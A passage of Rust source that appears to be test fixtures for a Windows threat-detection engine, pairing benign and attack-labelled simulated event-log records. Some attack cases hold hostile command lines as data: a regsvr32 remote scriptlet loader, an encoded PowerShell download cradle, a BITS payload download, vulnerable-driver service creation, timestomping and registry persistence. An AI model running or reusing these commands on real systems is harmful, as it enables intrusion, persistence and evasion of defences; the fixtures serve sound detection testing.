                ("Microsoft-Windows-DistributedCOM", "System", 10010, vec![("param1", "{9BA05972-F6A8-11CF-A442-00A0C90A8F39}")]),
                ("VSS", "Application", 8224, vec![("Data1", "\\\\?\\GLOBALROOT\\Device\\HarddiskVolumeShadowCopy3")]),
                ("Microsoft-Windows-RemoteDesktopServices-RdpCoreTS", "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational", 104, vec![("TimezoneBiasHour", "[1]")]),
                (SEC, "Security", 4672, vec![("SubjectUserName", "NETWORK SERVICE"), ("SubjectDomainName", "NT AUTHORITY"), ("PrivilegeList", "SeAssignPrimaryTokenPrivilege SeAuditPrivilege SeImpersonatePrivilege")]),
                (SEC, "Security", 4672, vec![("SubjectUserName", "Administrator"), ("SubjectDomainName", "WS01"), ("PrivilegeList", "SeSecurityPrivilege SeDebugPrivilege SeImpersonatePrivilege")]),
            ],
        },
        HostCase {
            name: "installer-self-update-and-inspection-tool",
            label: Label::Benign,
            events: vec![
                ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 11, vec![("Image", "C:\\Windows\\Temp\\Vendor Autoupdate\\installing\\installer.exe"), ("TargetFilename", "C:\\Program Files\\Vendor\\1.0\\core.dll"), ("Signed", "true"), ("SignatureStatus", "Valid"), ("Company", "Vendor"), ("Signer", "Vendor")]),
                ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 10, vec![("SourceImage", "C:\\Users\\a\\AppData\\Local\\Temp\\Procmon64.exe"), ("TargetImage", "C:\\Windows\\System32\\lsass.exe"), ("GrantedAccess", "0x1410")]),
                ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 10, vec![("SourceImage", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe"), ("TargetImage", "C:\\Windows\\System32\\lsass.exe"), ("GrantedAccess", "0x1410")]),
            ],
        },
        HostCase {
            name: "unsigned-installer-spoofs-vendor-directory",
            label: Label::Attack,
            events: vec![
                ("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 11, vec![("Image", "C:\\Windows\\Temp\\Vendor Autoupdate\\installing\\installer.exe"), ("TargetFilename", "C:\\Program Files\\Vendor\\1.0\\core.dll"), ("Signed", "false"), ("SignatureStatus", "Invalid"), ("Company", "Vendor")]),
            ],
        },
        HostCase {
            name: "console-and-disabled-account-logon-failures",
            label: Label::Benign,
            events: vec![
                (SEC, "Security", 4625, vec![("TargetUserName", "Administrator"), ("LogonType", "2"), ("IpAddress", "-"), ("Status", "0xc000006d"), ("WorkstationName", "WS01")]),
                (SEC, "Security", 4625, vec![("TargetUserName", "Student"), ("LogonType", "3"), ("IpAddress", "-"), ("Status", "0xc000006d"), ("WorkstationName", "WS01")]),
                (SEC, "Security", 4625, vec![("TargetUserName", "Operator"), ("LogonType", "3"), ("IpAddress", "-"), ("Status", "0xc000006d"), ("WorkstationName", "WS01")]),
            ],
        },
        HostCase {
            name: "password-spray-from-one-address",
            label: Label::Attack,
            events: vec![
                (SEC, "Security", 4625, vec![("TargetUserName", "alice"), ("LogonType", "3"), ("IpAddress", "10.20.0.50"), ("Status", "0xc000006d"), ("WorkstationName", "KALI")]),
                (SEC, "Security", 4625, vec![("TargetUserName", "bob"), ("LogonType", "3"), ("IpAddress", "10.20.0.50"), ("Status", "0xc000006d"), ("WorkstationName", "KALI")]),
                (SEC, "Security", 4625, vec![("TargetUserName", "carol"), ("LogonType", "3"), ("IpAddress", "10.20.0.50"), ("Status", "0xc000006d"), ("WorkstationName", "KALI")]),
            ],
        },
        HostCase {
            name: "sql-password-spray-from-one-client",
            label: Label::Attack,
            events: sql_failures,
        },
        HostCase {
            name: "rdp-tunnel-through-loopback",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4624, vec![("LogonType", "10"), ("TargetUserName", "IEUser"), ("IpAddress", "127.0.0.1"), ("AuthenticationPackageName", "Negotiate")])],
        },
        HostCase {
            name: "boot-configuration-with-debug-options-off",
            label: Label::Benign,
            events: vec![(SEC, "Security", 4826, vec![("TestSigning", "%%1843"), ("KernelDebug", "%%1843"), ("DisableIntegrityChecks", "%%1843"), ("FlightSigning", "%%1843")])],
        },
        HostCase {
            name: "boot-configuration-with-kernel-debugging-on",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4826, vec![("TestSigning", "%%1843"), ("KernelDebug", "%%1842"), ("DisableIntegrityChecks", "%%1843")])],
        },
        HostCase {
            name: "local-console-session-reports-local-address",
            label: Label::Benign,
            events: vec![(TS_LSM, TS_LSM_CHANNEL, 21, vec![("User", "WS01\\defaultuser0"), ("SessionID", "1"), ("Address", "LOCAL")])],
        },
        HostCase {
            name: "remote-session-from-public-address",
            label: Label::Attack,
            events: vec![(TS_LSM, TS_LSM_CHANNEL, 21, vec![("User", "WS01\\admin"), ("SessionID", "2"), ("Address", "203.0.113.45")])],
        },
        HostCase {
            name: "defender-materializes-default-configuration",
            label: Label::Benign,
            events: vec![(DEFENDER, DEFENDER_CHANNEL, 5007, vec![("Old Value", "Default\\Features\\TamperProtection = 0x0"), ("New Value", "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features\\TamperProtection = 0x0")])],
        },
        HostCase {
            name: "defender-exclusion-added",
            label: Label::Attack,
            events: vec![(DEFENDER, DEFENDER_CHANNEL, 5007, vec![("Old Value", ""), ("New Value", "HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Exclusions\\Paths\\C:\\Users\\Public = 0x0")])],
        },
        HostCase {
            name: "firewall-predefined-windows-rule-modified",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2005, vec![("RuleId", "WMI-RPCSS-In-TCP"), ("RuleName", "Windows Management Instrumentation (DCOM-In)"), ("ApplicationPath", "C:\\Windows\\system32\\svchost.exe"), ("ServiceName", "rpcss"), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "135"), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "firewall-predefined-kernel-rule-enabled",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2005, vec![("RuleId", "FPS-SMB-In-TCP"), ("RuleName", "File and Printer Sharing (SMB-In)"), ("ApplicationPath", "System"), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "445"), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "firewall-file-sharing-rule-with-generated-id-for-kernel-listener",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2004, vec![("RuleId", "{0CCF71E4-F533-4702-BCD2-78992F7377ED}"), ("RuleName", "File and Printer Sharing (SMB-In)"), ("ApplicationPath", "System"), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "445"), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "windows-homegroup-account-created",
            label: Label::Benign,
            events: vec![(SEC, "Security", 4720, vec![("TargetUserName", "HomeGroupUser$"), ("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("SubjectUserSid", "S-1-5-18")])],
        },
        HostCase {
            name: "hidden-computer-style-account-created",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4720, vec![("TargetUserName", "svc-backup$"), ("SubjectUserName", "admin"), ("SubjectDomainName", "WS01")])],
        },
        HostCase {
            name: "service-host-shell-without-recorded-command-line",
            label: Label::Benign,
            events: vec![(SEC, "Security", 4688, vec![("NewProcessName", "C:\\Windows\\System32\\cmd.exe"), ("ParentProcessName", "C:\\Windows\\System32\\svchost.exe"), ("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("SubjectUserSid", "S-1-5-18")])],
        },
        HostCase {
            name: "service-host-spawns-bare-interactive-shell",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4688, vec![("NewProcessName", "C:\\Windows\\System32\\cmd.exe"), ("ParentProcessName", "C:\\Windows\\System32\\svchost.exe"), ("CommandLine", "cmd.exe"), ("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("SubjectUserSid", "S-1-5-18")])],
        },
        HostCase {
            name: "script-reads-file-timestamps",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", 4104, vec![("ScriptBlockText", "$age = (Get-Date) - (Get-Item $path).CreationTime; if ($age.Days -gt 30) { Remove-Old $path }")])],
        },
        HostCase {
            name: "script-rewrites-file-timestamps",
            label: Label::Attack,
            events: vec![("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", 4104, vec![("ScriptBlockText", "$f = Get-Item C:\\Users\\Public\\a.exe; $f.CreationTime = Get-Date '2010-01-01'; $f.LastWriteTime = Get-Date '2010-01-01'")])],
        },
        HostCase {
            name: "store-lease-key-event-is-not-a-cloud-credential-change",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-Store", "Microsoft-Windows-Store/Operational", 8011, vec![("Event Name", "Lease:AddKey"), ("State Machine Name", "{A302D8FB-438F-453E-6752-8172449E3653}")])],
        },
        HostCase {
            name: "directory-audit-adds-service-principal-credential",
            label: Label::Attack,
            events: vec![("AzureADConnect", "Application", 1000, vec![("Data1", "Entra DirectoryAudit activity=Add service principal credentials app=prod-sync")])],
        },
        HostCase {
            name: "setup-client-started-by-session-manager",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 1, vec![("Image", "C:\\Windows\\System32\\setupcl.exe"), ("ParentImage", "C:\\Windows\\System32\\smss.exe"), ("CommandLine", "setupcl.exe")])],
        },
        HostCase {
            name: "session-manager-starts-unknown-program",
            label: Label::Attack,
            events: vec![("Microsoft-Windows-Sysmon", "Microsoft-Windows-Sysmon/Operational", 1, vec![("Image", "C:\\Windows\\System32\\updsvc.exe"), ("ParentImage", "C:\\Windows\\System32\\smss.exe"), ("CommandLine", "updsvc.exe")])],
        },
        HostCase {
            name: "firewall-opens-remote-desktop-to-any-address",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2004, vec![("RuleId", "{5C1F6B0E-1111-4A2B-9C3D-000000000001}"), ("RuleName", "Support"), ("ApplicationPath", ""), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "3389"), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "firewall-rule-deleted-by-service-host",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2006, vec![("RuleId", "{73A8D53D-AEE6-46E0-82FB-FA656E35D0ED}"), ("RuleName", "ByteCodeGeneration"), ("ModifyingUser", "S-1-5-80-1"), ("ModifyingApplication", "C:\\Windows\\System32\\svchost.exe")])],
        },
        HostCase {
            name: "firewall-newer-build-rule-added-for-store-app",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2097, vec![("RuleId", "{EBED45C7-66D6-4B9F-9250-205E8861A1F0}"), ("RuleName", "Xbox Game Bar Plugin"), ("ApplicationPath", ""), ("Direction", "1"), ("Action", "2"), ("LocalPorts", ""), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "firewall-newer-build-rule-opens-remote-desktop-to-any",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2097, vec![("RuleId", "{5C1F6B0E-2222-4A2B-9C3D-000000000002}"), ("RuleName", "Support"), ("ApplicationPath", ""), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "3389"), ("RemoteAddresses", "*")])],
        },
        HostCase {
            name: "firewall-audited-setting-turned-off",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4950, vec![("ProfileChanged", "Public"), ("SettingType", "Enable Windows Defender Firewall"), ("SettingValue", "No")])],
        },
        HostCase {
            name: "firewall-profile-default-inbound-allow",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2003, vec![("ProfileChanged", "Private"), ("SettingType", "Default Inbound Action"), ("SettingValue", "Allow"), ("ModifyingApplication", "C:\\Windows\\System32\\netsh.exe")])],
        },
        HostCase {
            name: "firewall-rule-deleted-by-powershell",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2006, vec![("RuleId", "{73A8D53D-AEE6-46E0-82FB-FA656E35D0ED}"), ("RuleName", "Block outbound C2"), ("ModifyingUser", "S-1-5-21-1-2-3-1001"), ("ModifyingApplication", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe")])],
        },
        HostCase {
            name: "firewall-profile-setting-other-than-enable-changed",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2003, vec![("ProfileChanged", "Public"), ("SettingType", "3"), ("SettingValue", "0"), ("ModifyingApplication", "C:\\Windows\\System32\\svchost.exe")])],
        },
        HostCase {
            name: "firewall-profile-turned-off",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2003, vec![("ProfileChanged", "Domain"), ("SettingType", "1"), ("SettingValue", "0"), ("ModifyingApplication", "C:\\Windows\\System32\\netsh.exe")])],
        },
        HostCase {
            name: "firewall-forged-predefined-id-from-user-path-tool",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2004, vec![("RuleId", "FPS-SMB-In-TCP"), ("RuleName", "File and Printer Sharing (SMB-In)"), ("ApplicationPath", ""), ("Direction", "1"), ("Action", "3"), ("LocalPorts", "3389"), ("RemoteAddresses", "*"), ("ModifyingApplication", "C:\\Users\\Public\\x.exe")])],
        },
        HostCase {
            name: "powershell-encoded-command-wrapping-a-script-path",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", 4104, vec![("ScriptBlockText", "<Arguments>/c PowerShell -ExecutionPolicy Bypass -OutputFormat Text -EncodedCommand QwA6AC8AVwBpAG4AZABvAHcAcwAvAFQAZQBtAHAALwBwAGEAYwBrAGUAcgAtAHcAaQBuAGQAbwB3AHMALQB1AHAAZABhAHQAZQAuAHAAcwAxAA==</Arguments>")])],
        },
        HostCase {
            name: "powershell-encoded-script-launch-with-plain-arguments",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", 4104, vec![("ScriptBlockText", "<Arguments>/c PowerShell -ExecutionPolicy Bypass -EncodedCommand QwA6AC8AVwBpAG4AZABvAHcAcwAvAFQAZQBtAHAALwBwAGEAYwBrAGUAcgAtAHcAaQBuAGQAbwB3AHMALQB1AHAAZABhAHQAZQAuAHAAcwAxACAALQBTAGUAYQByAGMAaABDAHIAaQB0AGUAcgBpAGEAIAAnAEkAcwBJAG4AcwB0AGEAbABsAGUAZAA9ADAAJwAgAC0ARgBpAGwAdABlAHIAcwAgACcAaQBuAGMAbAB1AGQAZQA6ACQAdAByAHUAZQAnACAALQBVAHAAZABhAHQAZQBMAGkAbQBpAHQAIAAxADAAMAAwAA==</Arguments>")])],
        },
        HostCase {
            name: "powershell-encoded-command-hiding-a-download-cradle",
            label: Label::Attack,
            events: vec![("Microsoft-Windows-PowerShell", "Microsoft-Windows-PowerShell/Operational", 4104, vec![("ScriptBlockText", "<Arguments>/c PowerShell -NoProfile -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMgAwADMALgAwAC4AMQAxADMALgA5AC8AYQAnACkA</Arguments>")])],
        },
        HostCase {
            name: "firewall-all-rules-reset-by-firewall-service",
            label: Label::Benign,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2033, vec![("Store Type", "12"), ("ModifyingUser", "S-1-5-80-3088073201-1464728630-1879813800-1107566885-823218052"), ("ModifyingApplication", "C:\\Windows\\System32\\svchost.exe")])],
        },
        HostCase {
            name: "firewall-all-rules-deleted-by-interactive-account",
            label: Label::Attack,
            events: vec![(FIREWALL, FIREWALL_CHANNEL, 2033, vec![("Store Type", "1"), ("ModifyingUser", "S-1-5-21-1-2-3-1001"), ("ModifyingApplication", "C:\\Windows\\System32\\netsh.exe")])],
        },
        HostCase {
            name: "bits-download-from-software-vendor-cdn",
            label: Label::Benign,
            events: vec![(BITS_PROVIDER, BITS_CHANNEL, 59, vec![("url", "https://edge.dropboxstatic.com/dbx-releng/client/Dropbox%20Offline%20Installer.exe"), ("name", "Dropbox Update")])],
        },
        HostCase {
            name: "error-reporting-for-a-scheduler-service-crash",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 1, vec![("Image", "C:\\Windows\\System32\\WerFault.exe"), ("CommandLine", "C:\\Windows\\system32\\WerFault.exe -u -p 3004 -s 632"), ("ParentImage", "C:\\Windows\\System32\\svchost.exe"), ("ParentCommandLine", "C:\\Windows\\System32\\svchost.exe -k netsvcs -p -s Schedule")])],
        },
        HostCase {
            name: "error-reporting-for-an-event-log-service-crash",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 1, vec![("Image", "C:\\Windows\\System32\\WerFault.exe"), ("CommandLine", "C:\\Windows\\system32\\WerFault.exe -u -p 3004 -s 632"), ("ParentImage", "C:\\Windows\\System32\\svchost.exe"), ("ParentCommandLine", "C:\\Windows\\System32\\svchost.exe -k LocalServiceNetworkRestricted -p -s EventLog")])],
        },
        HostCase {
            name: "compatibility-assistant-registry-mitigation-for-a-tool",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-Program-Compatibility-Assistant", "Microsoft-Windows-Application-Experience/Program-Compatibility-Assistant", 17, vec![("ExePath", "C:\\Users\\a\\Desktop\\procexp64.exe"), ("ResolverName", "WrpKeyMitigation")])],
        },
        HostCase {
            name: "control-panel-applet-opened-from-downloads",
            label: Label::Attack,
            events: vec![("Microsoft-Windows-Program-Compatibility-Assistant", "Microsoft-Windows-Application-Experience/Program-Compatibility-Assistant", 17, vec![("ExePath", "C:\\Users\\a\\Downloads\\Invoice@0582.cpl"), ("ResolverName", "ControlPanelApplet")])],
        },
        HostCase {
            name: "remote-client-opens-a-few-service-pipes",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\srvsvc")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\wkssvc")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\srvsvc")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\lsass")])],
        },
        HostCase {
            name: "remote-client-walks-many-named-pipes",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\lsass")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\browser")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\atsvc")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\epmapper")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\eventlog")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\ntsvcs")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\srvsvc")]), (SYSMON, SYSMON_CHANNEL, 18, vec![("EventType", "ConnectPipe"), ("Image", "System"), ("PipeName", "\\wkssvc")])],
        },
        HostCase {
            name: "remote-desktop-opens-a-device-redirection-channel",
            label: Label::Benign,
            events: vec![("Microsoft-Windows-RemoteDesktopServices-RdpCoreTS", "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational", 148, vec![("ChannelName", "rdpdr"), ("TunnelID", "0")])],
        },
        HostCase {
            name: "remote-desktop-requests-the-internal-ms-t120-channel",
            label: Label::Attack,
            events: vec![("Microsoft-Windows-RemoteDesktopServices-RdpCoreTS", "Microsoft-Windows-RemoteDesktopServices-RdpCoreTS/Operational", 148, vec![("ChannelName", "MS_T120"), ("TunnelID", "0")])],
        },
        HostCase {
            name: "vendor-helper-process-named-after-its-driver",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 1, vec![("Image", "C:\\Users\\a\\AppData\\Local\\Temp\\procexp152.exe"), ("CommandLine", "C:\\Users\\a\\AppData\\Local\\Temp\\procexp152.exe"), ("ParentImage", "C:\\Windows\\explorer.exe")])],
        },
        HostCase {
            name: "service-created-for-a-vulnerable-driver-from-public-folder",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 1, vec![("Image", "C:\\Windows\\System32\\sc.exe"), ("CommandLine", "sc create rtcore64 binPath= C:\\Users\\Public\\rtcore64.sys type= kernel"), ("ParentImage", "C:\\Windows\\System32\\cmd.exe")])],
        },
        HostCase {
            name: "security-product-opens-lsass-with-full-access",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 10, vec![("SourceImage", "C:\\Program Files (x86)\\Avira\\Antivirus\\AviraSecurityCenterAgent.exe"), ("TargetImage", "C:\\Windows\\System32\\lsass.exe"), ("GrantedAccess", "0x1fffff")])],
        },
        HostCase {
            name: "user-path-copy-named-like-a-security-product-opens-lsass",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 10, vec![("SourceImage", "C:\\Users\\Public\\avira\\agent.exe"), ("TargetImage", "C:\\Windows\\System32\\lsass.exe"), ("GrantedAccess", "0x1fffff")])],
        },
        HostCase {
            name: "wmi-provider-host-audited-lsass-handle",
            label: Label::Benign,
            events: vec![(SEC, "Security", 4663, vec![("ObjectName", "C:\\Windows\\System32\\lsass.exe"), ("ObjectType", "Process"), ("AccessMask", "0x1410"), ("ProcessName", "C:\\Windows\\System32\\wbem\\WmiPrvSE.exe")])],
        },
        HostCase {
            name: "user-path-copy-named-like-wmi-provider-host-audited-lsass-handle",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4663, vec![("ObjectName", "C:\\Windows\\System32\\lsass.exe"), ("ObjectType", "Process"), ("AccessMask", "0x1410"), ("ProcessName", "C:\\Users\\Public\\WmiPrvSE.exe")])],
        },
        HostCase {
            name: "windows-installer-opens-lsass-from-system-folder",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 10, vec![("SourceImage", "C:\\Windows\\System32\\msiexec.exe"), ("TargetImage", "C:\\Windows\\System32\\lsass.exe"), ("GrantedAccess", "0x1fffff")])],
        },
        HostCase {
            name: "powershell-native-version-two-host",
            label: Label::Benign,
            events: vec![(PS_PROVIDER, "Windows PowerShell", 400, vec![("Data1", "Available"), ("Data3", "HostName=ConsoleHost\n\tHostVersion=2.0\n\tEngineVersion=2.0")])],
        },
        HostCase {
            name: "powershell-version-two-engine-under-newer-host",
            label: Label::Attack,
            events: vec![(PS_PROVIDER, "Windows PowerShell", 400, vec![("Data1", "Available"), ("Data3", "HostName=ConsoleHost\n\tHostVersion=5.1.19041.1\n\tEngineVersion=2.0")])],
        },
        HostCase {
            name: "wmi-builtin-event-log-consumer-registered",
            label: Label::Benign,
            events: vec![(WMI_PROVIDER, WMI_CHANNEL, 5861, vec![("Consumer", "NTEventLogEventConsumer=\"SCM Event Log Consumer\"")])],
        },
        HostCase {
            name: "wmi-command-line-consumer-registered",
            label: Label::Attack,
            events: vec![(WMI_PROVIDER, WMI_CHANNEL, 5861, vec![("Consumer", "CommandLineEventConsumer=\"Updater\""), ("Possible cause", "Permanent")])],
        },
        HostCase {
            name: "bits-download-from-software-cdn",
            label: Label::Benign,
            events: vec![(BITS_PROVIDER, BITS_CHANNEL, 59, vec![("url", "https://oneclient.sfx.ms/Win/Prod/21.220/OneDriveSetup.exe"), ("name", "OneDrive Update")])],
        },
        HostCase {
            name: "bits-download-of-executable-from-bare-address",
            label: Label::Attack,
            events: vec![(BITS_PROVIDER, BITS_CHANNEL, 59, vec![("url", "http://203.0.113.9/payload.exe"), ("name", "update")])],
        },
        HostCase {
            name: "event-log-service-stops-during-shutdown",
            label: Label::Benign,
            events: vec![
                ("User32", "System", 1074, vec![("param1", "C:\\Windows\\system32\\winlogon.exe")]),
                ("Service Control Manager", "System", 7036, vec![("param1", "Windows Event Log"), ("param2", "stopped")]),
            ],
        },
        HostCase {
            name: "event-log-service-stops-while-running",
            label: Label::Attack,
            events: vec![("Service Control Manager", "System", 7036, vec![("param1", "Windows Event Log"), ("param2", "stopped")])],
        },
        HostCase {
            name: "spooler-registers-system-print-component",
            label: Label::Benign,
            events: vec![(SEC, "Security", 4688, vec![("NewProcessName", "C:\\Windows\\SysWOW64\\regsvr32.exe"), ("ParentProcessName", "C:\\Windows\\System32\\spoolsv.exe"), ("CommandLine", "C:\\Windows\\SysWOW64\\regsvr32.exe /s \"C:\\Windows\\SysWOW64\\PrintConfig.dll\""), ("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("SubjectUserSid", "S-1-5-18")])],
        },
        HostCase {
            name: "spooler-spawns-scriptlet-loader",
            label: Label::Attack,
            events: vec![(SEC, "Security", 4688, vec![("NewProcessName", "C:\\Windows\\System32\\regsvr32.exe"), ("ParentProcessName", "C:\\Windows\\System32\\spoolsv.exe"), ("CommandLine", "regsvr32 /s /n /u /i:http://203.0.113.9/a.sct scrobj.dll"), ("SubjectUserName", "WS01$"), ("SubjectDomainName", "WORKGROUP"), ("SubjectUserSid", "S-1-5-18")])],
        },
        HostCase {
            name: "console-subsystem-creates-service-host-thread",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 8, vec![("SourceImage", "C:\\Windows\\System32\\csrss.exe"), ("TargetImage", "C:\\Windows\\System32\\svchost.exe")])],
        },
        HostCase {
            name: "user-path-program-creates-remote-thread",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 8, vec![("SourceImage", "C:\\Users\\a\\AppData\\Local\\Temp\\x.exe"), ("TargetImage", "C:\\Windows\\System32\\svchost.exe")])],
        },
        HostCase {
            name: "installer-sets-file-creation-times",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 2, vec![("Image", "C:\\Users\\a\\Downloads\\vlc-3.0.16-win32.exe"), ("TargetFilename", "C:\\Program Files\\VideoLAN\\VLC\\vlc.exe")])],
        },
        HostCase {
            name: "script-host-sets-file-creation-time",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 2, vec![("Image", "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"), ("TargetFilename", "C:\\Users\\a\\AppData\\Roaming\\implant.dll")])],
        },
        HostCase {
            name: "unknown-user-path-program-sets-file-creation-time",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 2, vec![("Image", "C:\\Users\\a\\AppData\\Local\\Temp\\implant.exe"), ("TargetFilename", "C:\\Windows\\System32\\drivers\\etc\\hosts.dll")])],
        },
        HostCase {
            name: "servicing-imports-configuration-schema",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 13, vec![("Image", "C:\\Windows\\System32\\poqexec.exe"), ("TargetObject", "HKLM\\Schema\\wcm://Microsoft-Windows-Kernel32?version=10.0.20348.469\\metadata\\elements\\AppInit_DLLs"), ("Details", "(Empty)")])],
        },
        HostCase {
            name: "user-path-program-sets-appinit-dlls",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 13, vec![("Image", "C:\\Users\\a\\AppData\\Local\\Temp\\u.exe"), ("TargetObject", "HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Windows\\AppInit_DLLs"), ("Details", "C:\\Users\\a\\AppData\\Local\\Temp\\hook.dll")])],
        },
        HostCase {
            name: "session-manager-creates-registry-link-and-shell-notifies",
            label: Label::Benign,
            events: vec![
                (SYSMON, SYSMON_CHANNEL, 13, vec![("Image", "C:\\Windows\\System32\\smss.exe"), ("TargetObject", "HKLM\\SOFTWARE\\Wow6432Node\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options\\SymbolicLinkValue"), ("Details", "\\Registry\\Machine\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\Image File Execution Options")]),
                (SYSMON, SYSMON_CHANNEL, 12, vec![("Image", "C:\\Windows\\System32\\sihost.exe"), ("TargetObject", "HKU\\S-1-5-21-1-2-3-500\\Software\\Microsoft\\Windows\\CurrentVersion\\RunNotification")]),
            ],
        },
        HostCase {
            name: "user-path-program-adds-run-key",
            label: Label::Attack,
            events: vec![(SYSMON, SYSMON_CHANNEL, 13, vec![("Image", "C:\\Users\\a\\AppData\\Local\\Temp\\u.exe"), ("TargetObject", "HKU\\S-1-5-21-1-2-3-1001\\Software\\Microsoft\\Windows\\CurrentVersion\\Run\\Updater"), ("Details", "C:\\Users\\a\\AppData\\Local\\Temp\\u.exe")])],
        },
        HostCase {
            name: "elevated-binary-loads-native-image-cache",
            label: Label::Benign,
            events: vec![(SYSMON, SYSMON_CHANNEL, 7, vec![("Image", "C:\\Windows\\System32\\inetsrv\\InetMgr.exe"), ("ImageLoaded", "C:\\Windows\\assembly\\NativeImages_v4.0.30319_64\\System\\ab12\\System.ni.dll"), ("Signed", "false")])],
        },
        HostCase {
            name: "elevated-binary-loads-unsigned-user-path-module",
            label: Label::Attack,
